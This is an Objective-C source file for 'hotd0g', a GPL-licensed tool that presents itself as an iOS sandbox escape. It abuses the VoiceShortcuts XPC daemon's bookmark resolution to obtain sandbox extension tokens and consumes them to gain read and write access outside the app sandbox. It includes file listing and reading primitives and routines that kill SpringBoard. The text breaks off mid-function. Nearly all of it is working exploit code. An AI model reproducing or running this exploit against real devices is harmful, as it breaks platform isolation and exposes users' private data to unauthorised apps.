//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "Hotd0gShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/xattr.h>
#import <sys/sysctl.h>
#import <sys/wait.h>
#import <signal.h>
#import <spawn.h>
#import <string.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

/// Reads the issued extension class straight out of the token. Raw token bytes are
/// deliberately never returned for display or logging: they are capabilities, not diagnostics.
/// read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    // Already connected: hand back the live proxy instead of building a second
    // connection over the globals the first proxy still points at. Two concurrent
    // connects previously released gConn underneath an in-flight proxy and trapped.
    if (gProxy && gConn) {
        [lock unlock];
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES, @"gotProxy": @(gProxy != nil), @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"reused", @"shortcutCount": @(-1) };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { [lock unlock]; return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" }; }
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) { [lock unlock]; return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" }; }

    // Build the interface from the daemon's REAL protocol so the wire signature
    // cannot be mine to get wrong; fall back to the local declaration only if the
    // framework did not load.
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: real protocol absent, using local declaration");
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{ L(@"!! INTERRUPTED"); }];
    [gConn setInvalidationHandler:^{ L(@"!! INVALIDATED"); }];
    [gConn resume];
    L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed");

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        L(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
    }];

    // Harness control first. If this does not reply, nothing below it means anything.
    __block NSNumber *count = nil;
    __block NSString *cerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) cerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0;
    if (timedOut) {
        L(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
        [lock unlock];
        return @{ @"ok": @NO, @"gotProxy": @(gProxy != nil), @"protocolReal": @(real != nil),
                  @"control": @"no reply within 8s",
                  @"error": @"harness control did not reply" };
    }
    L(@"CONTROL getVoiceShortcuts -> count=%@ error=%@", count ?: @"nil", cerr ?: @"none");
    [lock unlock];
    return @{ @"ok": @YES, @"gotProxy": @(gProxy != nil), @"protocolReal": @(real != nil),
              @"control": count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied"),
              @"shortcutCount": count ?: @(-1) };
}

NSDictionary *hd_grant(NSString *path) {
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // bookmarkDataWithOptions: fails (NSCocoaError 260) for a path that cannot be
    // lstat'd, so such a path cannot be probed this way at all. errno=2 in the
    // pre-state means UNTESTED, not denied.
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> UNTESTED, bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@ — UNTESTED, not denied",
                             before[@"errnoValue"]] };
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            wrapperClass = NSStringFromClass([wo class]);
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
            }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        L(@"  resolveBookmarkData -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle >= 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"before": before,
              @"after": after };
}




#pragma mark - SwissKnife-compatible Library/Caches route

/// A Mobile Documents read-write grant is kept for the life of the process: on
/// iOS 27 it is the grant that makes the Library/Caches tree writable. There is
/// only one such extension per process, so it is cached and never re-consumed.
static int64_t gMobileDocumentsGrant = -1;

static NSString *RouteSummary(NSDictionary *result) {
    if (!result) return @"none";
    NSString *stage = result[@"stage"] ?: result[@"state"] ?: @"?";
    NSString *detail = result[@"error"] ?: result[@"detail"] ?: @"";
    return [NSString stringWithFormat:@"ok=%@ stage=%@ handle=%@ token=%@ detail=%@",
            result[@"ok"] ?: @NO, stage, result[@"handle"] ?: @(-1),
            result[@"tokenClass"] ?: @"none", detail.length ? detail : @"-"];
}

NSDictionary *hd_grant_library_route(NSString *path) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSString *mobileDocs = @"/private/var/mobile/Library/Mobile Documents";
    NSString *library = @"/private/var/mobile/Library";
    NSString *caches = @"/private/var/mobile/Library/Caches";

    // Only TelephonyUI cache paths are accepted by this route.
    if (![canonical hasPrefix:[caches stringByAppendingString:@"/"]]) {
        L(@"library-route path rejected: %@", canonical);
        return @{ @"ok": @NO, @"stage": @"path-rejected", @"path": canonical,
                  @"handle": @(-1), @"error": @"path must be under /private/var/mobile/Library/Caches" };
    }
    if (!gProxy) {
        NSDictionary *connection = hd_connect();
        if (!gProxy) {
            return @{ @"ok": @NO, @"stage": @"connect", @"path": canonical, @"handle": @(-1),
                      @"error": connection[@"error"] ?: @"VoiceShortcuts proxy unavailable" };
        }
    }

    NSDictionary *before = hd_status(canonical);
    L(@"library-route target=%@ BEFORE exists=%@ readable=%@ writable=%@",
      canonical, before[@"exists"], before[@"readable"], before[@"writable"]);

    // Step 1: Mobile Documents read-write grant (kept alive for this process).
    NSDictionary *mobileGrant = nil;
    if (gMobileDocumentsGrant < 0) {
        mobileGrant = hd_grant(mobileDocs);
        NSNumber *handle = mobileGrant[@"handle"];
        if ([mobileGrant[@"ok"] boolValue] && handle && handle.longLongValue >= 0)
            gMobileDocumentsGrant = handle.longLongValue;
        L(@"library-route stage=mobile-documents %@", RouteSummary(mobileGrant));
    } else {
        L(@"library-route stage=mobile-documents reused handle=%lld", gMobileDocumentsGrant);
    }

    if (mobileGrant) {
        NSNumber *mobileHandle = mobileGrant[@"handle"];
        if (![mobileGrant[@"ok"] boolValue] && mobileHandle && mobileHandle.longLongValue >= 0) {
            hd_release_grant(mobileHandle.longLongValue);
        }
    }

    // Step 2: grant the Library parent, exactly like SwissKnife does after Mobile Documents.
    NSDictionary *libraryGrant = hd_grant(library);
    L(@"library-route stage=library %@", RouteSummary(libraryGrant));

    NSDictionary *afterLibrary = hd_status(canonical);
    BOOL alreadyWritable = [afterLibrary[@"exists"] boolValue] &&
                           [afterLibrary[@"readable"] boolValue] &&
                           [afterLibrary[@"writable"] boolValue];
    L(@"library-route stage=after-library exists=%@ readable=%@ writable=%@",
      afterLibrary[@"exists"], afterLibrary[@"readable"], afterLibrary[@"writable"]);

    // Step 3: if the cache is still not writable, try the direct bookmark grant as well.
    NSDictionary *targetGrant = nil;
    if (!alreadyWritable) {
        targetGrant = hd_grant(canonical);
        L(@"library-route stage=target %@", RouteSummary(targetGrant));
    } else {
        L(@"library-route stage=target skipped already-writable=1");
    }

    NSDictionary *after = hd_status(canonical);
    BOOL targetGranted = [targetGrant[@"ok"] boolValue];
    BOOL writable = [after[@"exists"] boolValue] && [after[@"readable"] boolValue] && [after[@"writable"] boolValue];
    BOOL ok = targetGranted || writable;
    int64_t handle = -1;
    NSNumber *targetHandle = targetGrant[@"handle"];
    if (targetGranted && targetHandle && targetHandle.longLongValue >= 0)
        handle = targetHandle.longLongValue;
    if (!targetGranted && targetHandle && targetHandle.longLongValue >= 0) {
        hd_release_grant(targetHandle.longLongValue);
        handle = -1;
    }

    // The Library parent grant has done its job for this call; release it on every exit path.
    NSNumber *libraryHandle = libraryGrant[@"handle"];
    if (libraryHandle && libraryHandle.longLongValue >= 0) {
        hd_release_grant(libraryHandle.longLongValue);
    }

    NSString *detail = [NSString stringWithFormat:@"mobile-documents=%@; library=%@; target=%@; after readable=%@ writable=%@",
                        mobileGrant ? RouteSummary(mobileGrant) : @"reused",
                        RouteSummary(libraryGrant),
                        targetGrant ? RouteSummary(targetGrant) : @"skipped",
                        after[@"readable"] ?: @NO, after[@"writable"] ?: @NO];
    L(@"library-route result=%@ path=%@ %@", ok ? @"ok" : @"error", canonical, detail);
    return @{ @"ok": @(ok), @"stage": ok ? @"done" : @"library-route",
              @"resolvedPath": canonical, @"handle": @(handle),
              @"tokenClass": mobileGrant[@"tokenClass"] ?: libraryGrant[@"tokenClass"] ?: @"unknown",
              @"provider": @"mobile-documents+library", @"before": before, @"after": after,
              @"mobileDocuments": mobileGrant ?: @{}, @"library": libraryGrant,
              @"target": targetGrant ?: @{}, @"detail": ok ? @"access confirmed" : detail,
              @"error": ok ? @"" : detail };
}

#pragma mark - respring attempts

/// Runs a helper tool and reports its exit status. No shell is involved.
static NSDictionary *HDSpawnAndWait(NSString *executable, NSArray<NSString *> *arguments) {
    const char *path = executable.fileSystemRepresentation;
    if (!path || access(path, X_OK) != 0) {
        return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"%@ недоступен (errno %d)",
                  executable, errno] };
    }
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_addopen(&actions, STDOUT_FILENO, "/dev/null", O_WRONLY, 0);
    posix_spawn_file_actions_addopen(&actions, STDERR_FILENO, "/dev/null", O_WRONLY, 0);
    NSUInteger count = arguments.count;
    char **argv = calloc(count + 2, sizeof(char *));
    if (!argv) {
        posix_spawn_file_actions_destroy(&actions);
        return @{ @"ok": @NO, @"detail": @"calloc failed" };
    }
    for (NSUInteger i = 0; i < count; i++) argv[i] = (char *)[arguments[i] UTF8String];
    argv[count] = NULL;
    pid_t pid = 0;
    errno = 0;
    int rc = posix_spawn(&pid, path, &actions, NULL, argv, NULL);
    int spawnErrno = errno;
    free(argv);
    posix_spawn_file_actions_destroy(&actions);
    if (rc != 0) {
        return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"posix_spawn %@ -> %d (%s)",
                  executable, rc, strerror(rc)] };
    }
    int status = 0;
    pid_t waited = waitpid(pid, &status, 0);
    if (waited < 0) {
        return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"waitpid %@ errno=%d (%s)",
                  executable, errno, strerror(errno)] };
    }
    if (WIFEXITED(status)) {
        int code = WEXITSTATUS(status);
        return @{ @"ok": @(code == 0), @"detail": [NSString stringWithFormat:@"%@ exit=%d",
                  executable, code] };
    }
    if (WIFSIGNALED(status)) {
        return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"%@ terminated by signal %d",
                  executable, WTERMSIG(status)] };
    }
    return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"%@ status=%d spawnErrno=%d",
              executable, status, spawnErrno] };
}

static pid_t HDFindSpringBoardPID(NSMutableArray *parts) {
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0) {
        [parts addObject:[NSString stringWithFormat:@"sysctl(size) errno=%d (%s)", errno, strerror(errno)]];
        return 0;
    }
    struct kinfo_proc *procs = malloc(size);
    if (!procs) {
        [parts addObject:@"malloc failed"];
        return 0;
    }
    if (sysctl(mib, 4, procs, &size, NULL, 0) != 0) {
        [parts addObject:[NSString stringWithFormat:@"sysctl(list) errno=%d (%s)", errno, strerror(errno)]];
        free(procs);
        return 0;
    }
    int count = (int)(size / sizeof(struct kinfo_proc));
    pid_t found = 0;
    for (int i = 0; i < count; i++) {
        if (strcmp(procs[i].kp_proc.p_comm, "SpringBoard") == 0) {
            found = procs[i].kp_proc.p_pid;
            break;
        }
    }
    free(procs);
    [parts addObject:found > 0 ? [NSString stringWithFormat:@"pid=%d", found] : @"pid=not found"];
    return found;
}

static NSDictionary *HDRespringAttemptKill(void) {
    NSMutableArray *parts = [NSMutableArray array];
    pid_t pid = HDFindSpringBoardPID(parts);
    if (pid > 0) {
        errno = 0;
        int rc = kill(pid, SIGKILL);
        int e = errno;
        if (rc == 0) {
            [parts addObject:[NSString stringWithFormat:@"kill(%d, SIGKILL)=0", pid]];
            return @{ @"method": @"kill", @"ok": @YES,
                      @"detail": [parts componentsJoinedByString:@"; "] };
        }
        [parts addObject:[NSString stringWithFormat:@"kill(%d, SIGKILL)=-1 errno=%d (%s)", pid, e, strerror(e)]];
    }
    NSDictionary *killall = HDSpawnAndWait(@"/usr/bin/killall", @[@"killall", @"-9", @"SpringBoard"]);
    [parts addObject:[NSString stringWithFormat:@"posix_spawn killall: %@", killall[@"detail"] ?: @"?"]];
    return @{ @"method": @"kill", @"ok": killall[@"ok"] ?: @NO,
              @"detail": [parts componentsJoinedByString:@"; "] };
}

static NSDictionary *HDRespringAttemptLaunchctl(void) {
    NSDictionary *r = HDSpawnAndWait(@"/bin/launchctl",
        @[@"launchctl", @"kickstart", @"-k", @"system/com.apple.SpringBoard"]);
    return @{ @"method": @"launchctl", @"ok": r[@"ok"] ?: @NO, @"detail": r[@"detail"] ?: @"?" };
}

static NSDictionary *HDRespringAttemptNotify(void) {
    void *symbol = dlsym(RTLD_DEFAULT, "notify_post");
    if (!symbol) {
        void *lib = dlopen("/usr/lib/libnotify.dylib", RTLD_NOW);
        if (lib) symbol = dlsym(lib, "notify_post");
    }
    if (!symbol) {
        return @{ @"method": @"notify", @"ok": @NO, @"detail": @"notify_post недоступен" };
    }
    int (*post)(const char *) = (int (*)(const char *))symbol;
    errno = 0;
    int rc = post("com.apple.uikit.respring");
    int e = errno;
    return @{ @"method": @"notify", @"ok": @(rc == 0),
              @"detail": [NSString stringWithFormat:@"notify_post(com.apple.uikit.respring)=%d errno=%d (отправлено, без подтверждения)", rc, e] };
}

NSDictionary *hd_respring(void) {
    NSMutableArray *attempts = [NSMutableArray array];
    NSDictionary *winner = nil;
    // Strict order: kill first, launchctl only if kill failed, notify last.
    for (NSString *method in @[ @"kill", @"launchctl", @"notify" ]) {
        NSDictionary *attempt = nil;
        if ([method isEqualToString:@"kill"]) attempt = HDRespringAttemptKill();
        else if ([method isEqualToString:@"launchctl"]) attempt = HDRespringAttemptLaunchctl();
        else attempt = HDRespringAttemptNotify();
        [attempts addObject:attempt];
        L(@"respring method=%@ result=%@ detail=%@", attempt[@"method"],
          [attempt[@"ok"] boolValue] ? @"ok" : @"error", attempt[@"detail"] ?: @"");
        if ([attempt[@"ok"] boolValue]) { winner = attempt; break; }
    }
    NSString *method = winner[@"method"] ?: @"none";
